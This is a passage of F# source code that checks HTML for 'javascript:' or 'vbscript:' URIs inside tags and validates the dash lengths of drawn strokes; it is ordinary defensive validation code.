                                while k < n && isHtmlSpace html[k] do
                                    k <- k + 1

                                if k < n && html[k] = '=' then
                                    k <- k + 1

                                    while k < n && isHtmlSpace html[k] do
                                        k <- k + 1

                                    if k < n && (html[k] = '"' || html[k] = '\'') then
                                        let quote = html[k]
                                        k <- k + 1

                                        while k < n && html[k] <> quote && html[k] <> '<' && reason.IsNone do
                                            if startsAtFolded k "javascript:" || startsAtFolded k "vbscript:" then
                                                reason <-
                                                    Some
                                                        "contains a 'javascript:' or 'vbscript:' URI inside a tag attribute"
                                            else
                                                k <- k + 1

                                        if k < n && html[k] = quote then
                                            k <- k + 1
                                        elif k < n && html[k] = '<' then
                                            inTag <- false
                                    else
                                        while k < n
                                              && not (isHtmlSpace html[k])
                                              && html[k] <> '>'
                                              && html[k] <> '<'
                                              && reason.IsNone do
                                            if startsAtFolded k "javascript:" || startsAtFolded k "vbscript:" then
                                                reason <-
                                                    Some
                                                        "contains a 'javascript:' or 'vbscript:' URI inside a tag attribute"
                                            else
                                                k <- k + 1

                    i <- if k < n && html[k] = '>' then k + 1 else k

        // Fallback interior scan matching Sanitize.scrubPass for bare scheme tokens inside any `<...>` span.
        if reason.IsNone then
            for proto in [ "javascript:"; "vbscript:" ] do
                let mutable pos = 0

                while pos <= n - proto.Length && reason.IsNone do
                    if startsAtFolded pos proto then
                        let mutable b = pos - 1
                        let mutable settled = false
                        let mutable inside = false

                        while b >= 0 && not settled do
                            if html[b] = '<' then
                                inside <- true
                                settled <- true
                            elif html[b] = '>' then
                                settled <- true
                            else
                                b <- b - 1

                        if inside then
                            reason <- Some(sprintf "contains a '%s' URI inside an HTML tag" proto)
                        else
                            pos <- pos + proto.Length
                    else
                        pos <- pos + 1

        reason

/// The most lengths one dash holds (Phase 3126).
[<Literal>]
let maxStrokeDashLengths = 8

/// Phase 3126 (D90) — why `DrawStyle.strokeDash` is not a dash a host may draw,
/// or `None` when it is. SVG reads a malformed list as no dash and a canvas
/// throws on one, so every host asks here first and draws the stroke solid when
/// the answer is a reason.
let strokeDashProblem (lengths: float list) : string option =
    if List.isEmpty lengths then
        Some "holds no length"
    elif lengths.Length > maxStrokeDashLengths then
        Some(sprintf "holds %d lengths" lengths.Length)
    else
        lengths
        |> List.tryFind (fun v -> System.Double.IsNaN v || System.Double.IsInfinity v || v <= 0.0)
        |> Option.map (fun v ->
            if System.Double.IsNaN v || System.Double.IsInfinity v then
                "holds a length that is not a finite number"
            else
                sprintf "holds the length %g" v)
